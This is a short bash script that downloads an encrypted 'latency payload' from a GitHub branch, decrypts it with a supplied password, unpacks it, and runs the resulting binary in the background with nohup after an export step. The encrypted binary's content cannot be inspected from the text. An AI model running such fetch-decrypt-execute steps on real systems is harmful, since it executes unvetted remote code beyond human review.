#!/bin/bash
set -euo pipefail
PASS="${1:?missing password}"
cd /home/ubuntu/starfund
curl -fsSL 'https://raw.githubusercontent.com/antoniobottalico1505/btt-fusion-platform/tmp-latency-payload/latency_payload.enc' -o latency_payload.enc
openssl enc -d -aes-256-cbc -pbkdf2 -in latency_payload.enc -out latency_sweep_bundle.tgz -pass "pass:$PASS"
tar -xzf latency_sweep_bundle.tgz
chmod +x latency_sweep
python3 export_latency_data.py > latency_export.log 2>&1
if [ -f latency_sweep.pid ] && kill -0 "$(cat latency_sweep.pid)" 2>/dev/null; then
  kill "$(cat latency_sweep.pid)" 2>/dev/null || true
  sleep 1
fi
nohup ./latency_sweep > latency_sweep.log 2>&1 &
echo $! > latency_sweep.pid
echo "latency sweep started pid $(cat latency_sweep.pid)"
